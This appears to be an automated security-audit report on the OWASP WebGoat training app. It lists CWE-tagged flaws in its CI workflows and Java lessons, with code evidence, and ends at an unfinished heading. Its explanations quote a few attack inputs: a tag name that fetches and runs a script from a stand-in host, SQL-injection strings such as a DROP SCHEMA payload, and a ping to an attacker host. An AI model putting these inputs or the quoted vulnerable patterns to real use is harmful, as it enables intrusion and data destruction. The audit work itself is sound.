
## .github/workflows/build.yml

### [MEDIUM] Missing explicit `permissions` for GITHUB_TOKEN
- **File**: `.github/workflows/build.yml:3`
- **CWE**: CWE-732
- **Evidence**:
```
  on:
      pull_request:
          paths-ignore:
              - '.txt'
              - 'LICENSE'
              - 'docs/**'
          branches: [ main ]
      push:
          branches:
              - main
```
- **Explanation**: The workflow never sets `permissions:`, so the job runs with the repository's default `GITHUB_TOKEN` scope (often read/write). For same-repo pull requests and pushes to `main`, the token can be granted write access to the repository, and any step that runs untrusted PR-controlled code (e.g. `mvn verify`) inherits that token. Least-privilege `permissions: contents: read` should be set explicitly.

### [MEDIUM] Third-party actions referenced by mutable tags instead of commit SHAs
- **File**: `.github/workflows/build.yml:29`
- **CWE**: CWE-829
- **Evidence**:
```
              -   name: Pre-commit checks
                  uses: pre-commit/action@v3.0.1
              -   name: pre-commit-c-lite
                  uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: `pre-commit/action@v3.0.1` and `pre-commit-ci/lite-action@v1.2.0` are third-party actions pinned only to mutable version tags. If those tags are re-pointed (or the maintainer account is compromised), the workflow will execute attacker-controlled code in CI with the job's token and checkout of the PR/main tree. Pinning to a full commit SHA (and reviewing the action source) removes this supply-chain risk.

## .github/workflows/release.yml

### [MEDIUM] Command injection via untrusted tag name interpolated into shell scripts
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
...
            mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: `github.ref_name` (the tag name) is interpolated directly into `run:` shell commands. Git tag names may contain shell metacharacters (e.g. `$(...)`, backticks, `;`, `&`), so a tag such as `v$(curl evil.example/x|sh)` would be expanded by the shell before execution, running arbitrary commands in the release job with `contents: write` and Docker Hub credentials in scope. The same value flows into the `mvn versions:set` argument on line 30. The `if: github.repository == 'WebGoat/WebGoat'` guard only restricts the repository, not who can push tags, so a compromised or malicious tag push (or a tag pushed by a less-trusted maintainer) yields code execution in a job holding release and registry secrets. Use an environment variable passed via `env:` and reference it as `"$WEBGOAT_TAG_VERSION"` instead of `${{ ... }}` interpolation.

### [MEDIUM] Third-party actions pinned to mutable tags instead of commit SHAs
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-829
- **Evidence**:
```
        - uses: softprops/action-gh-release@v3
...
        - uses: devops-infra/action-commit-push@v1.5.0
...
        - uses: devops-infra/action-pull-request@v1.4.0
...
        - uses: docker/setup-qemu-action@v4.2.0
        - uses: docker/setup-buildx-action@v4
        - uses: docker/login-action@v4.7.0
        - uses: docker/build-push-action@v7.3.0
        - uses: actions/checkout@v7
```
- **Explanation**: All actions are referenced by mutable version tags rather than immutable commit SHAs. A compromised or re-tagged upstream action (or a typosquatted/hijacked tag) would execute arbitrary code in a job that holds `GITHUB_TOKEN` with `contents: write`, `pull-requests: write`, and Docker Hub credentials, and would push release artifacts and images to the public registry. Pinning to full-length commit SHAs (with a comment noting the version) prevents silent action replacement.

### [LOW] Broad write permissions and release environment not restricted to protected refs
- **File**: `.github/workflows/release.yml:11`
- **CWE**: CWE-732
- **Evidence**:
```
      permissions:
          contents: write
      environment:
        name: release
```
- **Explanation**: The release job grants `contents: write` and runs in the `release` environment on any `v*` tag push. There is no `ref`/`tag` restriction beyond the tag glob, and no explicit protection of the `release` environment (e.g. required reviewers) enforced in the workflow itself. Anyone able to push a `v*` tag to the repository triggers a release that publishes artifacts and Docker images to public registries. The environment protection rules must be enforced in repository settings; the workflow should not rely solely on the tag glob.

## Dockerfile

_No vulnerabilities found._

## pom.xml

_No vulnerabilities found._

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] Insecure deserialization with command execution in readObject
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-78 (OS Command Injection)
- **Evidence**:
```
  private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();
    ...
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: Any attacker who can supply a serialized `VulnerableTaskHolder` (e.g., via a deserialization endpoint, session/cache store, or message queue) causes arbitrary command execution at deserialization time. The guard only requires the action to start with "sleep" or "ping" and be under 22 characters, which is trivially bypassed with valid-prefix commands such as `ping -c 1 <attacker-host>` (SSRF/network probing) or `sleep 30` (denial of service), and the deserialization path itself is unauthenticated and unvalidated. Because `readObject` runs automatically during `ObjectInputStream.readObject()`, no explicit call is needed — the payload executes as soon as the object is deserialized, with the privileges of the application process.

### [HIGH] Weak allowlist / length check for command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:63`
- **CWE**: CWE-78 (OS Command Injection)
- **Evidence**:
```
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
```
- **Explanation**: The filter is a naive prefix-and-length check rather than a strict allowlist of exact commands. It permits attacker-controlled arguments (e.g., `ping` with attacker-chosen host/options, `sleep` with long durations), enabling SSRF, internal network probing, and resource exhaustion. Additionally, `taskAction` is used without null-safety (`startsWith` on a possibly null field), and the check does not constrain the arguments at all.

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] CSRF protection disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling CSRF protection means any state-changing request (e.g., POST /mail, admin actions, form logins) can be triggered cross-site by an attacker's page using the victim's authenticated session. An attacker can craft a malicious page that submits forms or triggers requests to the application, causing unauthorized actions on behalf of logged-in users.

### [HIGH] Security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling Spring Security's default headers removes protections such as X-Content-Type-Options, X-Frame-Options/frame-ancestors, Strict-Transport-Security, and Content-Security-Policy. This leaves the app exposed to clickjacking, MIME-sniffing attacks, and other header-dependent mitigations.

### [HIGH] Plaintext password encoder (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-256
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: Passwords are stored and compared in plaintext. Anyone with access to the user store (or a dump of it) can read all credentials directly, and authentication is trivially forgeable. This is a critical weakness for any real deployment.

### [MEDIUM] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-284
- **Evidence**:
```
"/actuator/**")
    .permitAll()
```
- **Explanation**: All actuator endpoints (health, metrics, env, beans, heapdump, etc.) are reachable without authentication. Depending on what is exposed, this can leak application configuration, environment variables, internal state, or allow unauthenticated state changes (e.g., restart/shutdown), giving an attacker a broad view of the running system.

### [MEDIUM] Unauthenticated POST to /mail endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-284
- **Evidence**:
```
.requestMatchers(HttpMethod.POST, "/mail")
.permitAll()
```
- **Explanation**: Any unauthenticated client can POST to /mail, allowing arbitrary mail delivery/injection into the mailbox. This can be abused to spam, inject content, or manipulate mailbox state without any identity verification.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Unauthenticated deletion of all mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The endpoint performs `mailboxRepository.deleteAll()` with no authentication or authorization check and no scoping to the caller's mailbox. Any unauthenticated or low-privilege user can wipe every recipient's mail, destroying data for all users.

### [HIGH] Unauthenticated, unvalidated email creation
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-862 (Missing Authorization) / CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
- **Evidence**:
```
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The endpoint accepts an arbitrary `Email` from the request body with no authentication check, no validation, and no restriction on the recipient. Anyone can inject emails into any recipient's mailbox (e.g., spoofing messages to other users), and the server blindly persists attacker-controlled content.

### [MEDIUM] Mailbox read/mark-read not scoped to authenticated user when authentication is absent
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:34`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) — weakly scoped
- **Evidence**:
```
String username = (null != authentication) ? authentication.getName() : "anonymous";
List<Email> emails = mailboxRepository.findByRecipientOrderByTimeDesc(username);
```
- **Explanation**: When no authentication is present, the controller falls back to the literal recipient "anonymous" rather than denying access. Combined with the unauthenticated POST endpoint, anonymous users can read and mark-read the shared "anonymous" mailbox and, via the POST endpoint, write into it. The fallback should be a 401/403 instead of a shared mailbox.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL injection via unsanitized username in CREATE SCHEMA statement
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a raw SQL statement. The username is attacker-controlled (it is accepted via `addUser(String username, String password)` and flows into `createLessonsForUser`). A username containing a double-quote and SQL payload (e.g. `x"; DROP SCHEMA public; --` or a crafted identifier) breaks out of the quoted identifier and executes arbitrary SQL with the privileges of the connecting role (`authorization dba`). This can lead to schema/data destruction or manipulation of the database. The same unsanitized username is also passed to `flywayLessons.apply(...)` (line 79), which likely uses it as a schema/target name, compounding the risk.

### [MEDIUM] Plaintext password storage
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:47`
- **CWE**: CWE-256
- **Evidence**:
```
var webGoatUser = userRepository.save(new WebGoatUser(username, password));
```
- **Explanation**: Passwords are stored as-is (the class javadoc at line 90-91 confirms `NoOpPasswordEncoder` is used). Anyone with read access to the user store (or who can query it) obtains all credentials in cleartext. Note this is a deliberate, documented design choice of the WebGoat training application, so it is reported as a weakness rather than an exploitable flaw in a production context.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass via ignored userId parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-287
- **Evidence**:
```
  public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }
```
- **Explanation**: The `userId` argument is never used. Verification is always performed against the hardcoded `verifyUserId` (1223445) and its stored answers, regardless of the account being verified. Any caller can verify any user's account using the single hardcoded credential set, and the method provides no binding between the submitted questions and the claimed identity.

### [HIGH] Authentication bypass via missing-key acceptance in verifyAccount
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:63`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```
    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
```
- **Explanation**: The checks only reject a submission when a key is present AND its value is wrong. Keys that are absent are silently skipped. Since the size check (line 59) only requires exactly two entries, an attacker can submit a map with two arbitrary keys (e.g. `{"foo":"x","bar":"y"}`), which passes the size check and both containsKey guards, causing `verifyAccount` to return `true` without providing any correct answers. This defeats the account-verification control entirely.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL injection via unsanitized password concatenation
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
```
- **Explanation**: The `password_login` request parameter is concatenated directly into the SQL string despite using a `PreparedStatement`, so the parameter binding is never used and the value is interpreted as SQL. An attacker can submit a crafted password (e.g. `' OR '1'='1` or a UNION/boolean-based payload) to alter the query, bypass the intended credential check, and read/extract data from `challenge_users`. The `username_login` value is restricted to `"Larry"` before the query, but the password is not, so injection remains fully reachable. (Note: this is the intentionally vulnerable WebGoat challenge, but as written it is a genuine injection flaw.)

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA generated with small public exponent (Fermat primes, including e=3)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE**: CWE-326
- **Evidence**:
```
      RSAKeyGenParameterSpec kpgSpec =
          new RSAKeyGenParameterSpec(
              2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The key pair is generated with a public exponent chosen at random from {3, 5, 17, 257, 65537}. When e=3 (or 5) is selected, RSA is vulnerable to low-exponent attacks: for small plaintext messages (m < n^(1/e)), the signature/encryption can be recovered directly via integer e-th root (e.g., Hastad-style / low-exponent attacks), and signatures with e=3 are not safe against such recovery. This weakens the RSA signature scheme used by `signMessage`/`verifyMessage`. A standard exponent (e.g., 65537) should be used.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Unsalted MD5 hashing of low-entropy secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-328
- **Evidence**:
```
String secret = SECRETS[new Random().nextInt(SECRETS.length)];

MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
```
- **Explanation**: The secret is a single value from a 5-entry list, hashed with unsalted MD5. Anyone who obtains the returned hash can trivially confirm the secret by brute-forcing the 5 candidates (or via rainbow tables), defeating the purpose of the hash. Note this is the intentional design of the WebGoat training lesson, but as written the code is cryptographically broken.

### [LOW] Insecure pseudo-random number generator for secret selection
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-338
- **Evidence**:
```
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is a non-cryptographic PRNG with a predictable seed; an attacker who can observe enough outputs (or the session state) can predict which secret is chosen, further weakening the (already low-entropy) secret selection.

Note: this file is part of WebGoat, an intentionally vulnerable training application, so these weaknesses are deliberate lesson material rather than defects in a production system. Also observed but not reported as security issues: the `getSha256` method reads session attribute `"sha256"` while storing `"sha256Hash"` (line 53 vs 57), causing the hash to be regenerated on every request — a functional bug, not a vulnerability.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [HIGH] Private key exposed via HTTP endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:49`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
  if (privateKey == null) {
    KeyPair keyPair = CryptoUtil.generateKeyPair();
    privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
    request.getSession().setAttribute("privateKeyString", privateKey);
    request.getSession().setAttribute("keyPair", keyPair);
  }
  return privateKey;
```
- **Explanation**: The `/crypto/signing/getprivate` endpoint returns the session's RSA private key in PEM format directly to the caller. Any client holding a valid session can retrieve the private key and use it to sign/verify messages, defeating the purpose of the key pair. (Note: this is the intended behavior of the WebGoat training lesson; in any real deployment this would be a critical key-exposure flaw.)

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled input
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:45`
- **CWE**: CWE-502
- **Evidence**:
```
b64token = token.replace('-', '+').replace('_', '/');

try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is base64-decoded and passed directly to `ObjectInputStream.readObject()` with no allowlist, filter, or type restriction. An attacker can supply a serialized payload that triggers arbitrary deserialization of gadget classes present on the classpath, leading to remote code execution or other impact. Note: this file is part of OWASP WebGoat, an intentionally vulnerable training application, so the flaw is by design for the lesson; it must not be deployed outside the training environment. A safe implementation would avoid Java native deserialization entirely (e.g., use a safe format such as JSON/Protobuf) or use a strict `ObjectInputFilter` allowlist and validate the deserialized type.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session ID generation enabling session hijacking
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:29`
- **CWE**: CWE-330 (Use of Insufficiently Random Values) / CWE-340
- **Evidence**:
```
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session identifiers are built from a single incrementing counter plus a millisecond timestamp, with no cryptographic randomness. An attacker who observes or guesses one session ID can enumerate subsequent IDs (`id+1`, `id+2`, ...) and replay them to authenticate as the victim, bypassing authentication entirely. The static, unsynchronized counter also makes IDs predictable across instances/threads.

### [MEDIUM] Non-thread-safe session store and unsynchronized static state
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:24`
- **CWE**: CWE-362 (Concurrent Execution using Shared Resource)
- **Evidence**:
```
private Queue<String> sessions = new LinkedList<>();
private static long id = new Random().nextLong() & Long.MAX_VALUE;
```
- **Explanation**: `LinkedList` is not thread-safe and the static `id` counter is incremented without synchronization. Concurrent requests can corrupt the session queue or produce duplicate/colliding session IDs, undermining the integrity of the session-tracking mechanism.

Note: this file is part of WebGoat, an intentionally vulnerable training application, so these weaknesses are deliberate teaching artifacts rather than defects in a production system.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) — unauthorized modification of another user's profile
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:51`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
// this is where it starts ... accepting the user submitted ID and assuming it will be the same
// as the logged in userId and not checking for proper authorization
// Except that this is a vulnerable app ... so we will
UserProfile currentUserProfile = new UserProfile(userId);
if (userSubmittedProfile.getUserId() != null
    && !userSubmittedProfile.getUserId().equals(authUserId)) {
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
  userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint takes `userId` from the path and the profile fields from the request body without verifying that the caller owns that `userId`. Any authenticated user can PUT to `/IDOR/profile/{victimUserId}` and overwrite another user's profile (color/role), including escalating role values. Note: this is the intentionally vulnerable lesson in WebGoat (the code comments state the flaw is deliberate for training), so it is not a defect to fix in the application itself — but it is a real, exploitable IDOR as written.

_Note: This file is part of WebGoat, a deliberately vulnerable training application; the vulnerability is the designed lesson objective, not an accidental defect._

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure direct object reference (IDOR) — unauthenticated/unauthorized profile access by userId
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:49`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
if (userId != null && !userId.equals(authUserId)) {
  // on the right track
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
  if (requestedProfile.getUserId() != null
      && requestedProfile.getUserId().equals("2342388")) {
```
- **Explanation**: The endpoint returns a profile for any `userId` supplied in the path with no authorization check — the only gate is that the session is authenticated as "tom" and the requested id differs from the session's own id. Any authenticated user can enumerate/access other users' profile data by changing the path variable. Note: this is the intentional, by-design vulnerability of the WebGoat IDOR lesson (the code comment explicitly says "secure code would ensure there was a horizontal access control check"), so it is not a defect to be fixed in this training application — it is the lesson itself. It should not be treated as a production-code finding; in a real application this pattern would be a critical horizontal-access-control failure.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded credentials and JWT signing secret in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
  private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The login password and the HS512 signing key are committed in plaintext. Anyone with source access (or who obtains the artifact) can authenticate as the privileged user and forge/sign arbitrary JWTs, defeating the entire token-based access control in this endpoint.

### [HIGH] Expired JWT accepted for token refresh
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124`
- **CWE**: CWE-347
- **Evidence**:
```
      } catch (ExpiredJwtException e) {
        user = (String) e.getClaims().get("user");
        refreshToken = (String) json.get("refresh_token");
      }
```
- **Explanation**: When the access token is expired, the exception is caught and the claims are still trusted to derive the user. An attacker holding an expired token (e.g., from a prior session) can exchange it for a fresh access token via `/JWT/refresh/newToken`, bypassing the expiry that is supposed to bound token lifetime.

### [MEDIUM] Single-use refresh token not enforced atomically
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:131`
- **CWE**: CWE-362
- **Evidence**:
```
      } else if (validRefreshTokens.contains(refreshToken)) {
        validRefreshTokens.remove(refreshToken);
        return ok(createNewTokens(user));
      }
```
- **Explanation**: `validRefreshTokens` is a plain `ArrayList` and the check-then-remove is not atomic. Concurrent requests with the same refresh token can both pass `contains` before either removes it, allowing a single-use refresh token to be redeemed multiple times and minting multiple new access tokens.

### [MEDIUM] Refresh tokens are global and not bound to a user/session
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:47`
- **CWE**: CWE-284
- **Evidence**:
```
  private static final List<String> validRefreshTokens = new ArrayList<>();
```
- **Explanation**: Refresh tokens are stored in a single static list with no association to the user who received them and no expiry. Any valid refresh token can be redeemed against any expired token the attacker possesses, and tokens remain valid indefinitely, so a stolen refresh token is reusable for the lifetime of the process.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hardcoded JWT secrets in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
```
- **Explanation**: The signing secrets are hardcoded in the source and shipped with the application. Anyone with access to the source (or the deployed artifact) can read the full set of candidate secrets and forge valid HS256 tokens for any claims, including `username=WebGoat`, bypassing the `login` check at line 70.

### [MEDIUM] Non-cryptographically secure randomness for secret selection
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:37`
- **CWE**: CWE-338
- **Evidence**:
```
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: `java.util.Random` is a predictable PRNG, not a CSPRNG. An attacker who can observe or predict the PRNG state (or simply enumerate the five known candidates) can determine which secret is in use, enabling forged tokens.

### [MEDIUM] Weak, low-entropy JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34`
- **CWE**: CWE-521
- **Evidence**:
```
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
```
- **Explanation**: The candidate secrets are short, common English words with only ~2.3 bits of entropy (5 choices). An attacker can trivially brute-force the signing key offline against any captured token and then mint valid tokens with arbitrary claims (e.g., `username=WebGoat`) to pass the `/JWT/secret` check.

Note: this file is part of WebGoat, a deliberately vulnerable training application, so these weaknesses are intentional lesson material rather than defects in a production system.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC signing key is a hardcoded, publicly visible constant (`"victory"`). Anyone with access to the source (or the deployed artifact) can sign arbitrary JWTs, including tokens with `admin=true`, bypassing the admin-only `/JWT/votings` reset endpoint and the user-validation logic.

### [HIGH] Substring-based user authorization check
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-863
- **Evidence**:
```
if (validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is the string `"TomJerrySylvester"`, and `String.contains()` performs a substring match. Any substring of that string (e.g. `"Tom"`, `"Jerry"`, `"T"`) is accepted as a valid user at login, in `getVotes` (line 144), and in `vote` (line 180). An attacker can log in as any substring "user" and cast votes / view user-level data without being a legitimate user.

### [MEDIUM] Session cookie set without security flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie is created with no `HttpOnly`, `Secure`, or `SameSite` attributes. It is readable from JavaScript (XSS can exfiltrate it) and is sent over plain HTTP and cross-site requests, increasing exposure of the bearer token.

### [LOW] Admin claim set as string and parsed via `Boolean.valueOf`
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:202`
- **CWE**: CWE-1287
- **Evidence**:
```
boolean isAdmin = Boolean.valueOf(String.valueOf(claims.get("admin")));
```
- **Explanation**: The admin flag is stored as a string (`"false"`) and re-parsed with `Boolean.valueOf`. Any non-`"true"` string (including `"TRUE"`, `"1"`, or arbitrary values) evaluates to `false`, and conversely a forged token with `admin="true"` is honored — combined with the hardcoded secret, this makes the admin check trivially bypassable. The claim should be a proper boolean and validated against a strict allowlist.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL injection via attacker-controlled JWT `kid` header
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value is taken directly from the untrusted JWT header and concatenated into a SQL query string. An attacker who can submit a crafted JWT (e.g., `{"kid": "' OR '1'='1"}` or a UNION/stacked payload) can inject arbitrary SQL into the `jwt_keys` lookup. This can be used to read the stored signing keys (defeating the JWT signature check), enumerate/exfiltrate the key table, or otherwise manipulate the database, and is the core flaw in this lesson. The fix is to use a parameterized query (`PreparedStatement` with `?`) and validate/whitelist the `kid` value.

Note: this file is part of WebGoat, a deliberately vulnerable training application, so the flaw is intentional for the lesson; it should not be deployed as-is in a real environment.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Credentials logged in plaintext (Base64-encoded) at startup
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```
  log.info(
      "Password for Admin: {}",
      Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The randomly generated Admin password is written to the application log at startup. Base64 is encoding, not encryption, so anyone with read access to the log (log aggregators, log files, monitoring systems, or anyone who can read the log stream) can trivially decode it and authenticate as Admin via the `/LogSpoofing/log-bleeding` endpoint. This is the intended lesson behavior in WebGoat, but as a code pattern it is a real weakness: secrets must never be written to logs, and the password should be kept in memory only (or delivered through a controlled channel) rather than logged.

Note: this file is part of OWASP WebGoat, an intentionally vulnerable training application, so the flaw is by design for the lesson. It should not be deployed outside the training environment.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected HTML/XSS via unescaped username in assignment output
